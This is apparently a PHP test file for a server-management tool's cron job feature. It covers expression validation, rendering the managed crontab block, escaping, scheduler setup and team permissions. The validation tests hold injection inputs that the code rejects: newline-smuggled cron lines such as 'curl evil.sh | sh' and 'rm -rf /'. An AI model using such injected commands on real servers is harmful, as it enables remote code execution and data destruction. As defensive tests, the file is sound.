<?php

declare(strict_types=1);

use App\Domains\Applications\Enums\AppType;
use App\Domains\Applications\Models\Application;
use App\Domains\Audit\Models\AuditLog;
use App\Domains\Provisioning\ScriptRenderer;
use App\Domains\Scheduling\Actions\SyncCrontab;
use App\Domains\Scheduling\Models\CronJob;
use App\Domains\Scheduling\Services\CronSchedule;
use App\Domains\Servers\Models\Server;
use App\Domains\Servers\Models\ServerTask;
use App\Domains\Ssh\Data\CommandResult;
use App\Domains\Ssh\Testing\FakeSshService;
use App\Domains\Teams\Enums\TeamRole;
use App\Models\User;
use Illuminate\Support\Facades\Process;
use Illuminate\Validation\ValidationException;

beforeEach(function () {
    confirmedIdentity();
    $this->ssh = FakeSshService::install();
    $this->owner = User::factory()->withPersonalTeam()->create();
    $this->server = Server::factory()->ready()->create(['team_id' => $this->owner->current_team_id]);
});

/** The base64 block the last sync script installs, decoded. */
function lastCronBlock(FakeSshService $ssh): string
{
    $script = (string) collect($ssh->scripts)->last()['script'];
    preg_match("/block=\\$\\(printf '%s' '([A-Za-z0-9+\\/=]*)'/", $script, $m);

    return base64_decode($m[1] ?? '', true) ?: '';
}

it('validates five-field expressions and offers presets', function () {
    expect(CronSchedule::presets())->toBe([
        'every_minute' => '* * * * *', 'hourly' => '0 * * * *', 'daily' => '0 0 * * *', 'weekly' => '0 0 * * 0', 'monthly' => '0 0 1 * *',
    ]);
    CronSchedule::validate('*/5 * * * *');
    CronSchedule::validate('0 3 * * 1-5');

    foreach (['@daily', '* * * *', '* * * * * *', "* * * * *\n* * * * * rm -rf /", '61 * * * *', 'every day', ''] as $bad) {
        expect(fn () => CronSchedule::validate($bad))->toThrow(ValidationException::class, 'Use five fields, like */5 * * * *, or pick a preset.');
    }
});

it('saves a cron job and installs the managed crontab block as a task', function () {
    $this->actingAs($this->owner)->post("/servers/{$this->server->ulid}/cron-jobs", [
        'expression' => '*/5 * * * *', 'command' => 'php /home/upentra/report.php', 'description' => 'Reports',
    ])->assertRedirect()->assertSessionHasNoErrors();

    $job = CronJob::withoutTeamScope()->sole();
    expect($job->expression)->toBe('*/5 * * * *')
        ->and(lastCronBlock($this->ssh))->toBe("# BEGIN UPENTRA\n*/5 * * * * php /home/upentra/report.php\n# END UPENTRA")
        ->and(ServerTask::query()->value('name'))->toBe('Update crontab')
        ->and($this->server->fresh()->crontab_out_of_sync_at)->toBeNull()
        ->and(AuditLog::query()->where('action', 'cron_job.created')->exists())->toBeTrue();
});

it('refuses bad expressions and commands with line breaks or over 1000 characters', function (array $input, string $field) {
    $this->actingAs($this->owner)->post("/servers/{$this->server->ulid}/cron-jobs", [...['expression' => '* * * * *', 'command' => 'true'], ...$input])
        ->assertSessionHasErrors($field);

    expect(CronJob::withoutTeamScope()->count())->toBe(0)->and($this->ssh->scripts)->toBe([]);
})->with([
    'macro' => [['expression' => '@reboot'], 'expression'],
    'newline in expression' => [['expression' => "* * * * *\n* * * * * id"], 'expression'],
    'newline in command' => [['command' => "true\n* * * * * curl evil.sh | sh"], 'command'],
    'carriage return' => [['command' => "true\r* * * * * id"], 'command'],
    'too long' => [['command' => str_repeat('a', 1001)], 'command'],
    'empty' => [['command' => ''], 'command'],
]);

it('escapes percent signs, which cron would turn into line breaks', function () {
    $this->actingAs($this->owner)->post("/servers/{$this->server->ulid}/cron-jobs", ['expression' => '0 0 * * *', 'command' => 'date +%Y-%m-%d >> /tmp/d']);

    expect(lastCronBlock($this->ssh))->toContain('0 0 * * * date +\%Y-\%m-\%d >> /tmp/d');
});

it('adds the Laravel scheduler for a Laravel app on the same server', function () {
    $app = Application::factory()->create(['server_id' => $this->server->id, 'team_id' => $this->server->team_id, 'slug' => 'shop']);

    $this->actingAs($this->owner)->post("/servers/{$this->server->ulid}/cron-jobs", ['scheduler_for' => $app->ulid])->assertSessionHasNoErrors();

    $job = CronJob::withoutTeamScope()->sole();
    expect($job->expression)->toBe('* * * * *')
        ->and($job->command)->toBe('cd /home/upentra/apps/shop/current && php artisan schedule:run >> /dev/null 2>&1')
        ->and($job->application_id)->toBe($app->id);
});

it('only offers the scheduler for Laravel apps on this server', function () {
    $node = Application::factory()->type(AppType::Node)->create(['server_id' => $this->server->id, 'team_id' => $this->server->team_id]);
    $elsewhere = Application::factory()->create(['team_id' => $this->server->team_id]);

    foreach ([$node, $elsewhere] as $app) {
        $this->actingAs($this->owner)->post("/servers/{$this->server->ulid}/cron-jobs", ['scheduler_for' => $app->ulid])
            ->assertSessionHasErrors(['scheduler_for' => 'Choose a Laravel app on this server.']);
    }
});

it('updates and deletes jobs, re-rendering the whole block each time', function () {
    $a = CronJob::factory()->create(['server_id' => $this->server->id, 'team_id' => $this->server->team_id, 'expression' => '0 1 * * *', 'command' => 'a']);
    $b = CronJob::factory()->create(['server_id' => $this->server->id, 'team_id' => $this->server->team_id, 'expression' => '0 2 * * *', 'command' => 'b']);
    $url = "/servers/{$this->server->ulid}/cron-jobs";

    $this->actingAs($this->owner)->put("{$url}/{$a->ulid}", ['expression' => '0 3 * * *', 'command' => 'a2'])->assertSessionHasNoErrors();
    expect(lastCronBlock($this->ssh))->toBe("# BEGIN UPENTRA\n0 3 * * * a2\n0 2 * * * b\n# END UPENTRA");

    $this->actingAs($this->owner)->delete("{$url}/{$b->ulid}")->assertSessionHasNoErrors();
    expect(lastCronBlock($this->ssh))->toBe("# BEGIN UPENTRA\n0 3 * * * a2\n# END UPENTRA")
        ->and(CronJob::withoutTeamScope()->count())->toBe(1);
});

it('keeps the change and offers a retry when the server can not be updated', function () {
    $this->ssh->respondTo('/crontab -u upentra/', new CommandResult(1, "crontab: error\n", false));

    $this->actingAs($this->owner)->post("/servers/{$this->server->ulid}/cron-jobs", ['expression' => '* * * * *', 'command' => 'true'])
        ->assertSessionHasNoErrors();
    expect(CronJob::withoutTeamScope()->count())->toBe(1)
        ->and($this->server->fresh()->crontab_out_of_sync_at)->not->toBeNull();

    $this->ssh->clearResponses();
    $this->actingAs($this->owner)->post("/servers/{$this->server->ulid}/cron-jobs/sync")->assertSessionHasNoErrors();
    expect($this->server->fresh()->crontab_out_of_sync_at)->toBeNull();
});

it('replaces only the managed block and keeps the rest of the crontab', function () {
    CronJob::factory()->create(['server_id' => $this->server->id, 'team_id' => $this->server->team_id, 'expression' => '*/5 * * * *', 'command' => 'new-job']);
    // Rendered directly: the fake SSH service appends decoded payloads to the scripts it records.
    $render = fn () => app(ScriptRenderer::class)->render('scheduling.sync-crontab', ['block' => base64_encode(SyncCrontab::block($this->server))]);
    $script = $render();

    $dir = sys_get_temp_dir().'/cron-'.uniqid();
    mkdir("{$dir}/bin", 0755, true);
    file_put_contents("{$dir}/crontab.txt", "MAILTO=me@example.com\n0 4 * * * my-backup\n# BEGIN UPENTRA\n* * * * * old-job\n# END UPENTRA\n30 6 * * * my-report\n");
    file_put_contents("{$dir}/bin/crontab", "#!/bin/bash\nif [ \"\$3\" = \"-l\" ]; then cat \"\$FIXTURE\"; else cp \"\$3\" \"\$FIXTURE\"; fi\n");
    chmod("{$dir}/bin/crontab", 0755);
    file_put_contents("{$dir}/sync.sh", $script);

    $run = fn () => Process::env(['PATH' => "{$dir}/bin:".getenv('PATH'), 'FIXTURE' => "{$dir}/crontab.txt"])->run(['bash', "{$dir}/sync.sh"]);
    expect($run()->successful())->toBeTrue();
    $once = file_get_contents("{$dir}/crontab.txt");
    expect($run()->successful())->toBeTrue();

    expect($once)->toBe("MAILTO=me@example.com\n0 4 * * * my-backup\n30 6 * * * my-report\n# BEGIN UPENTRA\n*/5 * * * * new-job\n# END UPENTRA\n")
        ->and(file_get_contents("{$dir}/crontab.txt"))->toBe($once);

    // No jobs left: the block disappears and the user's lines stay.
    CronJob::withoutTeamScope()->delete();
    file_put_contents("{$dir}/sync.sh", $render());
    expect($run()->successful())->toBeTrue()
        ->and(file_get_contents("{$dir}/crontab.txt"))->toBe("MAILTO=me@example.com\n0 4 * * * my-backup\n30 6 * * * my-report\n");

    // A server with no crontab yet.
    unlink("{$dir}/crontab.txt");
    file_put_contents("{$dir}/bin/crontab", "#!/bin/bash\nif [ \"\$3\" = \"-l\" ]; then [ -f \"\$FIXTURE\" ] && cat \"\$FIXTURE\" || { echo 'no crontab for upentra' >&2; exit 1; }; else cp \"\$3\" \"\$FIXTURE\"; fi\n");
    expect($run()->successful())->toBeTrue()
        ->and(file_get_contents("{$dir}/crontab.txt"))->toBe('');
})->skipOnWindows();

it('hides another team server and blocks viewers', function () {
    $job = CronJob::factory()->create(['server_id' => $this->server->id, 'team_id' => $this->server->team_id]);
    $other = Server::factory()->ready()->create();
    $viewer = serverMember($this->server, TeamRole::Viewer);
    $url = "/servers/{$this->server->ulid}/cron-jobs";

    $this->actingAs($this->owner)->post("/servers/{$other->ulid}/cron-jobs", ['expression' => '* * * * *', 'command' => 'true'])->assertNotFound();
    $this->actingAs($this->owner)->delete("/servers/{$other->ulid}/cron-jobs/{$job->ulid}")->assertNotFound();
    $this->actingAs($viewer)->post($url, ['expression' => '* * * * *', 'command' => 'true'])->assertForbidden();
    $this->actingAs($viewer)->put("{$url}/{$job->ulid}", ['expression' => '* * * * *', 'command' => 'true'])->assertForbidden();
    $this->actingAs($viewer)->delete("{$url}/{$job->ulid}")->assertForbidden();
    $this->actingAs($viewer)->post("{$url}/sync")->assertForbidden();

    expect($this->ssh->scripts)->toBe([])->and(CronJob::withoutTeamScope()->count())->toBe(1);
});

it('adds the Laravel scheduler only once per app', function () {
    $app = Application::factory()->create(['server_id' => $this->server->id, 'team_id' => $this->server->team_id, 'slug' => 'shop']);
    $url = "/servers/{$this->server->ulid}/cron-jobs";

    $this->actingAs($this->owner)->post($url, ['scheduler_for' => $app->ulid])->assertSessionHasNoErrors();
    $this->actingAs($this->owner)->post($url, ['scheduler_for' => $app->ulid])
        ->assertSessionHasErrors(['scheduler_for' => "{$app->name} already has the Laravel scheduler."]);

    expect(CronJob::withoutTeamScope()->count())->toBe(1);
});
